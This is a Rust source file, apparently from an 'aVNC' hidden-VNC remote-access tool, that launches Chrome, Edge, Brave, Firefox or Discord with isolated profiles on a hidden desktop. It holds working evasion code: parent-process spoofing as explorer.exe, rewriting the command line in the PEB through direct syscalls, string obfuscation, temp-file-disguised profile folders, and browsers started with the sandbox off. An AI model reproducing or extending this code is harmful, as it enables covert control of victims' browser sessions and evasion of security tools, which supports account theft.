pub mod paths;
pub mod syscalls;
pub mod desktop;
pub mod window;
pub mod session;

pub use desktop::VirtualDesktop;
pub use window::find_avnc_window;
pub use session::AvncSession;

use anyhow::Result;

#[cfg(windows)]
use windows::Win32::Foundation::{HANDLE, CloseHandle};

#[cfg(windows)]
pub struct JobGuard {
    pub handle: Option<HANDLE>,
    pub terminate_on_drop: bool,
}

#[cfg(windows)]
impl Drop for JobGuard {
    fn drop(&mut self) {
        if let Some(h) = self.handle {
            unsafe {
                if self.terminate_on_drop {
                    tracing::info!("JobGuard: Automatically terminating process tree in job");
                    let _ = windows::Win32::System::JobObjects::TerminateJobObject(h, 0);
                }
                let _ = CloseHandle(h);
            }
        }
    }
}

#[cfg(windows)]
fn create_env_block(appdata: &str, local_appdata: &str) -> Vec<u16> {
    use std::collections::BTreeMap;
    
    let mut vars: BTreeMap<String, String> = std::env::vars()
        .map(|(k, v)| (k.to_uppercase(), format!("{}={}", k, v)))
        .collect();
        
    vars.insert(obf_macro::obf!("APPDATA").as_str().to_string(), format!("APPDATA={}", appdata));
    vars.insert(obf_macro::obf!("LOCALAPPDATA").as_str().to_string(), format!("LOCALAPPDATA={}", local_appdata));
    
    let mut block = Vec::with_capacity(vars.values().map(|v| v.len() + 1).sum::<usize>() + 1);
    for v in vars.values() {
        block.extend(v.encode_utf16());
        block.push(0);
    }
    block.push(0);
    block
}

#[cfg(windows)]
pub fn spawn_isolated_app(
    raw_path: &str,
    job_guard: &mut JobGuard,
    desktop_name: Option<&str>,
) -> Result<(u32, std::path::PathBuf)> {
    paths::cleanup_old_profiles();

    let expanded_cmdline = paths::expand_env_vars(raw_path);
    let (mut program, mut args) = paths::parse_command_line(&expanded_cmdline);

    if program.to_lowercase().contains("discord\\update.exe")
        && let Some(real_discord) = paths::find_latest_discord_exe() {
            tracing::info!("aVNC: Intercepted Discord launcher, resolved to direct exe: '{}'", real_discord);
            program = real_discord;
            args = Vec::new();
        }

    let resolved_program = paths::resolve_browser_path(&program);
    tracing::info!("aVNC: Spawning isolated program: '{}' (resolved from '{}') with args {:?}", resolved_program, program, args);

    let local_appdata = std::env::var(obf_macro::obf!("LOCALAPPDATA").as_str())
        .unwrap_or_else(|_| std::env::temp_dir().to_string_lossy().to_string());
    
    let ts = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let avnc_profile_dir = std::path::PathBuf::from(&local_appdata).join(obf_macro::obf!("Temp").as_str()).join(format!("~DF{:016X}.tmp", ts));
    let avnc_appdata = avnc_profile_dir.join(obf_macro::obf!("Roaming").as_str());
    let avnc_localappdata = avnc_profile_dir.join(obf_macro::obf!("Local").as_str());
    let _ = std::fs::create_dir_all(&avnc_appdata);
    let _ = std::fs::create_dir_all(&avnc_localappdata);

    let mut full_cmdline = format!("\"{}\"", resolved_program);
    
    let prog_lower = resolved_program.to_lowercase();
    let is_chromium = prog_lower.contains("chrome") || prog_lower.contains("msedge") || prog_lower.contains("brave");
    
    if is_chromium {
        let user_data = if prog_lower.contains("chrome") {
            avnc_localappdata.join(obf_macro::obf!("Google").as_str()).join(obf_macro::obf!("Chrome").as_str()).join(obf_macro::obf!("User Data").as_str())
        } else if prog_lower.contains("msedge") {
            avnc_localappdata.join(obf_macro::obf!("Microsoft").as_str()).join(obf_macro::obf!("Edge").as_str()).join(obf_macro::obf!("User Data").as_str())
        } else {
            avnc_localappdata.join(obf_macro::obf!("BraveSoftware").as_str()).join(obf_macro::obf!("Brave-Browser").as_str()).join(obf_macro::obf!("User Data").as_str())
        };
        let _ = std::fs::create_dir_all(&user_data);
        args.push(format!("--user-data-dir={}", user_data.to_string_lossy()));
        args.push(obf_macro::obf!("--no-first-run").as_str().to_string());
        args.push(obf_macro::obf!("--no-default-browser-check").as_str().to_string());
        args.push(obf_macro::obf!("--no-sandbox").as_str().to_string());
        args.push(obf_macro::obf!("--allow-no-sandbox-job").as_str().to_string());
        args.push(obf_macro::obf!("--disable-3d-apis").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu").as_str().to_string());
        args.push(obf_macro::obf!("--disable-d3d11").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu-compositing").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu-rasterization").as_str().to_string());
        args.push(obf_macro::obf!("--password-store=basic").as_str().to_string());
        args.push(obf_macro::obf!("--use-mock-keychain").as_str().to_string());
        args.push(obf_macro::obf!("--disable-sync").as_str().to_string());
        args.push(obf_macro::obf!("--disable-background-networking").as_str().to_string());
        args.push(obf_macro::obf!("--disable-component-update").as_str().to_string());
        args.push(obf_macro::obf!("--disable-extensions").as_str().to_string());
        args.push(obf_macro::obf!("--force-device-scale-factor=1").as_str().to_string());
    } else if prog_lower.contains("discord.exe") {
        let user_data = avnc_localappdata.join(obf_macro::obf!("Discord").as_str()).join(obf_macro::obf!("User Data").as_str());
        let _ = std::fs::create_dir_all(&user_data);
        args.push(format!("--user-data-dir={}", user_data.to_string_lossy()));
        args.push(obf_macro::obf!("--no-sandbox").as_str().to_string());
        args.push(obf_macro::obf!("--allow-no-sandbox-job").as_str().to_string());
        args.push(obf_macro::obf!("--disable-3d-apis").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu").as_str().to_string());
        args.push(obf_macro::obf!("--disable-d3d11").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu-compositing").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu-rasterization").as_str().to_string());
        args.push(obf_macro::obf!("--force-device-scale-factor=1").as_str().to_string());
    } else if prog_lower.contains(obf_macro::obf!("firefox.exe").as_str()) {
        let user_data = avnc_localappdata.join(obf_macro::obf!("Mozilla").as_str()).join(obf_macro::obf!("Firefox").as_str()).join(obf_macro::obf!("Profiles").as_str()).join(obf_macro::obf!("cumster").as_str());
        let _ = std::fs::create_dir_all(&user_data);
        
        let user_js_path = user_data.join("user.js");
        let prefs = "user_pref(\"layers.acceleration.disabled\", true);\n\
                     user_pref(\"gfx.direct2d.disabled\", true);\n\
                     user_pref(\"gfx.webrender.all\", false);\n\
                     user_pref(\"gfx.webrender.software\", true);\n\
                     user_pref(\"layout.css.devPixelsPerPx\", \"1.0\");\n";

        let _ = std::fs::write(user_js_path, prefs);

        args.push(obf_macro::obf!("-no-remote").as_str().to_string());
        args.push(obf_macro::obf!("-profile").as_str().to_string());
        args.push(user_data.to_string_lossy().to_string());
    }

    for arg in args {
        full_cmdline.push(' ');
        full_cmdline.push_str(&arg);
    }

    let mut env_block = create_env_block(&avnc_appdata.to_string_lossy(), &avnc_localappdata.to_string_lossy());
    let mut cmdline_utf16: Vec<u16> = full_cmdline.encode_utf16().collect();
    cmdline_utf16.push(0);
    
    let mut resolved_program_utf16: Vec<u16> = resolved_program.encode_utf16().collect();
    resolved_program_utf16.push(0);
    
    let dummy_cmdline = String::from(obf_macro::obf!("\"C:\\Windows\\System32\\explorer.exe\"").as_str());
    let mut dummy_cmdline_utf16: Vec<u16> = dummy_cmdline.encode_utf16().collect();
    dummy_cmdline_utf16.push(0);
    
    use windows::Win32::System::Threading::{CreateProcessW, PROCESS_INFORMATION, NORMAL_PRIORITY_CLASS, STARTF_USESHOWWINDOW, CREATE_UNICODE_ENVIRONMENT, InitializeProcThreadAttributeList, UpdateProcThreadAttribute, DeleteProcThreadAttributeList, CREATE_SUSPENDED};
    use windows::Win32::UI::WindowsAndMessaging::SW_SHOWNORMAL;
    use windows::Win32::System::Threading::{PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, STARTUPINFOEXW};
    use windows::Win32::Foundation::BOOL;
    use windows::core::{PWSTR, PCWSTR};

    // 1. Find explorer.exe to spoof as parent
    let mut parent_handle: Option<HANDLE> = None;
    if desktop_name.is_none() {
        unsafe {
            use windows::Win32::System::Diagnostics::ToolHelp::{CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, PROCESSENTRY32W, TH32CS_SNAPPROCESS};
            use windows::Win32::System::Threading::{OpenProcess, PROCESS_CREATE_PROCESS};
            let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            if let Ok(snapshot) = snapshot
                && !snapshot.is_invalid() {
                    let mut pe32 = PROCESSENTRY32W::default();
                    pe32.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;
                    if Process32FirstW(snapshot, &mut pe32).is_ok() {
                        loop {
                            let name = String::from_utf16_lossy(&pe32.szExeFile);
                            if name.starts_with(obf_macro::obf!("explorer.exe").as_str())
                                && let Ok(h) = OpenProcess(PROCESS_CREATE_PROCESS, BOOL(0), pe32.th32ProcessID) {
                                    parent_handle = Some(h);
                                    break;
                                }
                            if Process32NextW(snapshot, &mut pe32).is_err() {
                                break;
                            }
                        }
                    }
                    let _ = CloseHandle(snapshot);
                }
        }
    }

    let mut siex = STARTUPINFOEXW::default();
    siex.StartupInfo.cb = std::mem::size_of::<STARTUPINFOEXW>() as u32;
    siex.StartupInfo.dwFlags = STARTF_USESHOWWINDOW;
    siex.StartupInfo.wShowWindow = SW_SHOWNORMAL.0 as u16;
    
    let mut _desk_utf16 = Vec::new();
    if let Some(dname) = desktop_name {
        _desk_utf16 = format!("{}\0", dname).encode_utf16().collect();
        siex.StartupInfo.lpDesktop = PWSTR(_desk_utf16.as_mut_ptr());
    }

    let is_virtual_desktop = desktop_name.is_some();
    let mut attr_size = 0;
    let mut attr_list = Vec::new();
    let mut process_flags = NORMAL_PRIORITY_CLASS | CREATE_UNICODE_ENVIRONMENT;
    if !is_virtual_desktop {
        process_flags |= CREATE_SUSPENDED;
    }

    if !is_virtual_desktop && parent_handle.is_some() {
        unsafe {
            let _ = InitializeProcThreadAttributeList(windows::Win32::System::Threading::LPPROC_THREAD_ATTRIBUTE_LIST::default(), 1, 0, &mut attr_size);
        }
        attr_list = vec![0u8; attr_size];
        let lp_attr_list = windows::Win32::System::Threading::LPPROC_THREAD_ATTRIBUTE_LIST(attr_list.as_mut_ptr() as *mut _);
        unsafe {
            if InitializeProcThreadAttributeList(lp_attr_list, 1, 0, &mut attr_size).is_ok()
                && let Some(ref h) = parent_handle
                && UpdateProcThreadAttribute(
                    lp_attr_list,
                    0,
                    PROC_THREAD_ATTRIBUTE_PARENT_PROCESS as usize,
                    Some(h as *const _ as *const std::ffi::c_void),
                    std::mem::size_of::<HANDLE>(),
                    None,
                    None,
                ).is_ok() {
                    siex.lpAttributeList = lp_attr_list;
                    process_flags |= windows::Win32::System::Threading::EXTENDED_STARTUPINFO_PRESENT;
                    tracing::info!("{}", obf_macro::obf!("aVNC: PPID Spoofing enabled (parent: explorer.exe)").as_str());
                }
        }
    }

    let mut pi = PROCESS_INFORMATION::default();

    let create_res = unsafe {
        CreateProcessW(
            PCWSTR(resolved_program_utf16.as_ptr()),
            PWSTR(if is_virtual_desktop { cmdline_utf16.as_mut_ptr() } else { dummy_cmdline_utf16.as_mut_ptr() }),
            None,
            None,
            BOOL(0),
            process_flags,
            Some(env_block.as_mut_ptr() as *const _),
            PCWSTR::null(),
            &siex.StartupInfo,
            &mut pi,
        )
    };
    
    if let Some(h) = parent_handle {
        unsafe { let _ = CloseHandle(h); }
    }
    
    if process_flags & windows::Win32::System::Threading::EXTENDED_STARTUPINFO_PRESENT != windows::Win32::System::Threading::PROCESS_CREATION_FLAGS(0) {
        let lp_attr_list = windows::Win32::System::Threading::LPPROC_THREAD_ATTRIBUTE_LIST(attr_list.as_mut_ptr() as *mut _);
        unsafe { DeleteProcThreadAttributeList(lp_attr_list); }
    }
    
    create_res.map_err(|e| anyhow::anyhow!("CreateProcessW failed: {}", e))?;
    
    if !is_virtual_desktop {
        unsafe {
            // PEB Spoofing for Command Line
            use windows::Win32::System::Diagnostics::Debug::{ReadProcessMemory, WriteProcessMemory};
            use windows::Win32::System::Memory::{VirtualAllocEx, MEM_COMMIT, MEM_RESERVE, PAGE_READWRITE};
            
            let ssn = syscalls::syscalls::get_ssn_by_name(obf_macro::obf!("NtQueryInformationProcess").as_str());
            if ssn != 0 {
                let stub = syscalls::syscalls::create_syscall_stub(ssn);
                if !stub.is_null() {
                    let nt_query_information_process: unsafe extern "system" fn(
                        HANDLE, u32, *mut std::ffi::c_void, u32, *mut u32
                    ) -> i32 = std::mem::transmute(stub);

                    let mut pbi = syscalls::PROCESS_BASIC_INFORMATION {
                        exit_status: 0,
                        _padding1: 0,
                        peb_base_address: std::ptr::null_mut(),
                        affinity_mask: 0,
                        base_priority: 0,
                        _padding2: 0,
                        unique_process_id: 0,
                        inherited_from_unique_process_id: 0,
                    };
                    
                    let mut ret_len = 0;
                    let status = nt_query_information_process(
                        pi.hProcess,
                        0, // ProcessBasicInformation
                        &mut pbi as *mut _ as *mut std::ffi::c_void,
                        std::mem::size_of::<syscalls::PROCESS_BASIC_INFORMATION>() as u32,
                        &mut ret_len,
                    );

                    if status >= 0 && !pbi.peb_base_address.is_null() {
                        let mut peb = std::mem::MaybeUninit::<syscalls::PEB>::uninit();
                        let mut bytes_read = 0;
                        if ReadProcessMemory(pi.hProcess, pbi.peb_base_address as *const _, peb.as_mut_ptr() as *mut _, std::mem::size_of::<syscalls::PEB>(), Some(&mut bytes_read)).is_ok() {
                            let peb = peb.assume_init();
                            if !peb.process_parameters.is_null() {
                                let mut params = std::mem::MaybeUninit::<syscalls::RTL_USER_PROCESS_PARAMETERS>::uninit();
                                if ReadProcessMemory(pi.hProcess, peb.process_parameters as *const _, params.as_mut_ptr() as *mut _, std::mem::size_of::<syscalls::RTL_USER_PROCESS_PARAMETERS>(), Some(&mut bytes_read)).is_ok() {
                                    let mut params = params.assume_init();
                                    
                                    let real_byte_len = ((cmdline_utf16.len() - 1) * 2) as u16;
                                    let mut bytes_written = 0;
                                    
                                    // SOTA Memory Allocation for real command line
                                    let alloc_size = real_byte_len as usize + 2;
                                    let new_cmdline_mem = VirtualAllocEx(pi.hProcess, None, alloc_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
                                    
                                    if !new_cmdline_mem.is_null() {
                                        let _ = WriteProcessMemory(
                                            pi.hProcess,
                                            new_cmdline_mem,
                                            cmdline_utf16.as_ptr() as *const _,
                                            alloc_size,
                                            Some(&mut bytes_written)
                                        );
                                        
                                        params.command_line.buffer = new_cmdline_mem as *mut u16;
                                        params.command_line.length = real_byte_len;
                                        params.command_line.maximum_length = real_byte_len + 2;
                                        
                                        // Overwrite the UNICODE_STRING inside RTL_USER_PROCESS_PARAMETERS
                                        let p_cmdline = peb.process_parameters as usize + 0x70; // Offset of CommandLine in x64
                                        let _ = WriteProcessMemory(
                                            pi.hProcess,
                                            p_cmdline as *mut _,
                                            &params.command_line as *const _ as *const _,
                                            std::mem::size_of::<syscalls::UNICODE_STRING>(),
                                            Some(&mut bytes_written)
                                        );
                                        tracing::info!("aVNC: PEB spoofed command line successfully with SOTA memory allocation (Direct Syscall)");
                                    }
                                }
                            }
                        }
                    }
                    let _ = windows::Win32::System::Memory::VirtualFree(stub, 0, windows::Win32::System::Memory::MEM_RELEASE);
                }
            }
            
            if let Some(job) = job_guard.handle {
                let _ = windows::Win32::System::JobObjects::AssignProcessToJobObject(job, pi.hProcess);
            }
            let _ = windows::Win32::System::Threading::ResumeThread(pi.hThread);
            let _ = CloseHandle(pi.hThread);
            let _ = CloseHandle(pi.hProcess);
        }
    } else {
        unsafe {
            if let Some(job) = job_guard.handle {
                let _ = windows::Win32::System::JobObjects::AssignProcessToJobObject(job, pi.hProcess);
            }
            let _ = CloseHandle(pi.hThread);
            let _ = CloseHandle(pi.hProcess);
        }
    }

    Ok((pi.dwProcessId, avnc_profile_dir))
}

#[cfg(windows)]
#[cfg(test)]
mod tests {
    use super::paths::parse_command_line;

    #[test]
    fn test_parse_command_line() {
        let (prog, args) = parse_command_line(r#""C:\Program Files\Google\Chrome\Application\chrome.exe" --arg1 "some value" --arg2"#);
        assert_eq!(prog, r#"C:\Program Files\Google\Chrome\Application\chrome.exe"#);
        assert_eq!(args, vec!["--arg1".to_string(), "some value".to_string(), "--arg2".to_string()]);

        let (prog, args) = parse_command_line(r#"notepad.exe "hello world.txt""#);
        assert_eq!(prog, "notepad.exe");
        assert_eq!(args, vec!["hello world.txt".to_string()]);

        let (prog, args) = parse_command_line(r#"C:\MySpace\app.exe --my-arg="some spaced arg""#);
        assert_eq!(prog, r#"C:\MySpace\app.exe"#);
        assert_eq!(args, vec![r#"--my-arg=some spaced arg"#.to_string()]);
    }
}
